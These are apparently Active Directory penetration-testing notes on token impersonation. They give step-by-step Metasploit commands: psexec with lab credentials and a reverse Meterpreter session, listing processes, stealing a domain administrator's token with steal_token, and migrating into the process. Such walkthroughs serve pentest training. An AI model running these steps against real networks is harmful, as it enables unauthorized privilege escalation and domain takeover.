---
description: >-
  Active Directory security notes for Token Impersonation, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Token Impersonation

For this part, we use `Metasploit`.

{% code overflow="wrap" %}
```bash
msfconsole
```
{% endcode %}

We assume that we have already compromised the `user1` account.

{% code overflow="wrap" %}
```bash
use exploit/windows/smb/psexec

show options
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3319).png" alt=""><figcaption></figcaption></figure>

We then configure the module with the correct parameters.

{% code overflow="wrap" %}
```bash
set rhosts 172.16.0.10
set rport 445
set smbdomain WHOAMI
set smbuser user1
set smbpass Password1234
set lhost 172.16.0.2
set lport 4444

run
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3320).png" alt=""><figcaption></figcaption></figure>

From `Meterpreter`, we list the active processes on the machine.

{% code overflow="wrap" %}
```bash
ps
```
{% endcode %}

Some processes may belong to a domain administrator.

<figure><img src="../../.gitbook/assets/image (3321).png" alt=""><figcaption></figcaption></figure>

We can then steal the targeted process's token from its PID.

{% code overflow="wrap" %}
```bash
steal_token 6984 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3322).png" alt=""><figcaption></figcaption></figure>

This token corresponds to the opening session of the administrator account.

If we now open a shell, it runs in the context of that user.

{% code overflow="wrap" %}
```bash
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3323).png" alt=""><figcaption></figcaption></figure>

Another possibility: migrate our load into this process to inherit its context.

If necessary, we can first return to our initial context.

{% code overflow="wrap" %}
```bash
rev2self
```
{% endcode %}

We then launch the migration to the targeted PID.

{% code overflow="wrap" %}
```bash
migrate 6984
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3324).png" alt=""><figcaption></figcaption></figure>

The limit remains simple: if the process dies, the migrated session also falls.

> 172.16.0.10 - Meterpreter session 1 closed. Reason: Died

<figure><img src="../../.gitbook/assets/image (3325).png" alt="" width="547"><figcaption></figcaption></figure>
